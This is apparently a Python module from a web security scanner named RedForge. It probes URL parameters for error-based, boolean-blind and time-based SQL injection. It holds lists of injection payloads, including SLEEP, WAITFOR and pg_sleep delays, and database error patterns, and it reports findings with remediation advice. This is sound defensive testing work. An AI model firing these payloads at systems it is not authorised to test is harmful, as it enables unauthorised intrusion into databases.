"""
RedForge — SQL Injection Module
Tests parameters for error-based, boolean-blind, and time-based SQL injection indicators.
OWASP A03:2021 — Injection
"""

import re
import asyncio
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

from backend.core.plugin_loader import BaseModule


# Common SQL error patterns from major database engines
SQL_ERROR_PATTERNS = [
    # MySQL
    r"you have an error in your sql syntax",
    r"warning.*mysql",
    r"unclosed quotation mark",
    r"mysql_fetch",
    r"mysql_num_rows",
    r"MySqlException",
    # PostgreSQL
    r"pg_query\(\)",
    r"pg_exec\(\)",
    r"valid PostgreSQL result",
    r"PSQLException",
    r"org\.postgresql\.util",
    # MS SQL
    r"microsoft sql native client error",
    r"mssql_query\(\)",
    r"unclosed quotation mark after the character string",
    r"\bOLE DB\b.*\bSQL Server\b",
    r"SQLServer JDBC Driver",
    # Oracle
    r"ORA-\d{5}",
    r"oracle.*driver",
    r"oracle\.jdbc",
    # SQLite
    r"SQLite3::query",
    r"SQLITE_ERROR",
    r"sqlite3\.OperationalError",
    r"unrecognized token",
    # Generic
    r"SQL syntax.*MySQL",
    r"syntax error.*sql",
    r"SQL command not properly ended",
    r"unexpected end of SQL command",
    r"unterminated quoted string",
]

# Error-based payloads
ERROR_PAYLOADS = [
    "'",
    "\"",
    "' OR '1'='1",
    "\" OR \"1\"=\"1",
    "' OR '1'='1' --",
    "1' ORDER BY 1--+",
    "1' ORDER BY 100--+",
    "') OR ('1'='1",
    "1 AND 1=1",
    "1 AND 1=2",
    "1' AND '1'='1",
    "1' AND '1'='2",
]

# Time-based payloads (response delay detection)
TIME_PAYLOADS = [
    ("1' AND SLEEP(5)--", 5),
    ("1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--", 5),
    ("1; WAITFOR DELAY '0:0:5'--", 5),
    ("1' || pg_sleep(5)--", 5),
]


class SQLiModule(BaseModule):
    MODULE_NAME = "sqli"
    MODULE_CATEGORY = "Injection"
    MODULE_DESCRIPTION = "Tests parameters for error-based, boolean-blind, and time-based SQL injection indicators"
    OWASP_MAPPING = "A03:2021 Injection"
    DEFAULT_SEVERITY = "critical"

    async def run(self, target_url: str, config: dict | None = None) -> list[dict]:
        self.status = "running"
        self._log(f"Starting SQLi scan against {target_url}")

        parsed = urlparse(target_url)
        params = parse_qs(parsed.query)

        if not params:
            # Try to discover parameters from the page
            self._log("No URL parameters found — testing common injection points")
            await self._test_common_endpoints(target_url)
        else:
            total_tests = len(params) * (len(ERROR_PAYLOADS) + len(TIME_PAYLOADS) + 2)
            completed = 0

            for param_name in params:
                # Error-based testing
                self._log(f"Testing parameter '{param_name}' for error-based SQLi")
                for payload in ERROR_PAYLOADS:
                    await self._test_error_based(target_url, parsed, params, param_name, payload)
                    completed += 1
                    self.update_progress(completed / total_tests)

                # Boolean-blind testing
                self._log(f"Testing parameter '{param_name}' for boolean-blind SQLi")
                await self._test_boolean_blind(target_url, parsed, params, param_name)
                completed += 1
                self.update_progress(completed / total_tests)

                # Time-based testing
                self._log(f"Testing parameter '{param_name}' for time-based SQLi")
                for payload, delay in TIME_PAYLOADS:
                    await self._test_time_based(target_url, parsed, params, param_name, payload, delay)
                    completed += 1
                    self.update_progress(completed / total_tests)

        self.status = "completed"
        self.update_progress(1.0)
        self._log(f"SQLi scan complete — {len(self.findings)} findings")
        return self.findings

    async def _test_error_based(self, target_url, parsed, params, param_name, payload):
        """Test for SQL errors in response body."""
        injected_params = dict(params)
        injected_params[param_name] = [payload]

        new_query = urlencode(injected_params, doseq=True)
        injected_url = urlunparse(parsed._replace(query=new_query))

        try:
            response = await self.request_engine.get(injected_url)
            body = response.text.lower()

            for pattern in SQL_ERROR_PATTERNS:
                if re.search(pattern, body, re.IGNORECASE):
                    self.add_finding(
                        title=f"Error-Based SQL Injection in '{param_name}'",
                        description=(
                            f"Parameter '{param_name}' appears vulnerable to error-based SQL injection. "
                            f"The payload `{payload}` triggered a database error pattern: `{pattern}`"
                        ),
                        severity="critical",
                        evidence={
                            "request": f"GET {injected_url}",
                            "response": body[:2000],
                            "payload": payload,
                            "matched_pattern": pattern,
                            "parameter": param_name,
                        },
                        remediation=(
                            "Use parameterized queries (prepared statements) instead of string concatenation. "
                            "Implement input validation and use an ORM where possible. "
                            "Ensure detailed database errors are not exposed in production responses."
                        ),
                        cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
                    )
                    return  # one finding per param per payload type is enough
        except Exception as e:
            self._log(f"Error testing {param_name}: {e}")

    async def _test_boolean_blind(self, target_url, parsed, params, param_name):
        """Test for boolean-blind SQLi by comparing true/false condition responses."""
        # Get baseline response
        try:
            baseline = await self.request_engine.get(target_url)
            baseline_len = len(baseline.text)

            # Test true condition
            true_params = dict(params)
            true_params[param_name] = ["1' AND '1'='1"]
            true_url = urlunparse(parsed._replace(query=urlencode(true_params, doseq=True)))
            true_response = await self.request_engine.get(true_url)

            # Test false condition
            false_params = dict(params)
            false_params[param_name] = ["1' AND '1'='2"]
            false_url = urlunparse(parsed._replace(query=urlencode(false_params, doseq=True)))
            false_response = await self.request_engine.get(false_url)

            # If true response matches baseline but false doesn't, likely blind SQLi
            true_len = len(true_response.text)
            false_len = len(false_response.text)

            if (
                abs(true_len - baseline_len) < 50
                and abs(false_len - baseline_len) > 100
                and true_response.status_code == baseline.status_code
                and false_response.status_code != baseline.status_code
            ):
                self.add_finding(
                    title=f"Boolean-Blind SQL Injection in '{param_name}'",
                    description=(
                        f"Parameter '{param_name}' shows differential responses for true/false SQL conditions, "
                        f"indicating a boolean-blind SQL injection vulnerability. "
                        f"True response: {true_len} bytes, False response: {false_len} bytes, "
                        f"Baseline: {baseline_len} bytes."
                    ),
                    severity="critical",
                    evidence={
                        "request_true": f"GET {true_url}",
                        "request_false": f"GET {false_url}",
                        "baseline_length": baseline_len,
                        "true_length": true_len,
                        "false_length": false_len,
                        "parameter": param_name,
                    },
                    remediation=(
                        "Use parameterized queries. Implement WAF rules for SQL injection patterns. "
                        "Conduct a full code review of all database query construction."
                    ),
                    cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
                )
        except Exception as e:
            self._log(f"Boolean-blind test error for {param_name}: {e}")

    async def _test_time_based(self, target_url, parsed, params, param_name, payload, expected_delay):
        """Test for time-based blind SQLi by measuring response delay."""
        injected_params = dict(params)
        injected_params[param_name] = [payload]
        injected_url = urlunparse(parsed._replace(query=urlencode(injected_params, doseq=True)))

        try:
            import time
            start = time.monotonic()
            await self.request_engine.get(injected_url)
            elapsed = time.monotonic() - start

            if elapsed >= expected_delay * 0.8:  # 80% of expected delay
                self.add_finding(
                    title=f"Time-Based Blind SQL Injection in '{param_name}'",
                    description=(
                        f"Parameter '{param_name}' is vulnerable to time-based blind SQL injection. "
                        f"The payload `{payload}` caused a {elapsed:.1f}s delay "
                        f"(expected ~{expected_delay}s)."
                    ),
                    severity="critical",
                    evidence={
                        "request": f"GET {injected_url}",
                        "payload": payload,
                        "response_time": f"{elapsed:.2f}s",
                        "expected_delay": f"{expected_delay}s",
                        "parameter": param_name,
                    },
                    remediation=(
                        "Use parameterized queries (prepared statements). "
                        "Never construct SQL queries with user-supplied input via string concatenation."
                    ),
                    cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
                )
        except Exception as e:
            self._log(f"Time-based test error for {param_name}: {e}")

    async def _test_common_endpoints(self, target_url):
        """When no parameters are found, try common injection points."""
        common_params = ["id", "page", "user", "search", "q", "item", "category", "product"]

        for param in common_params:
            test_url = f"{target_url.rstrip('/')}?{param}=1"
            parsed = urlparse(test_url)
            params = parse_qs(parsed.query)

            for payload in ERROR_PAYLOADS[:3]:  # Test only a few payloads
                await self._test_error_based(test_url, parsed, params, param, payload)

        self.update_progress(1.0)
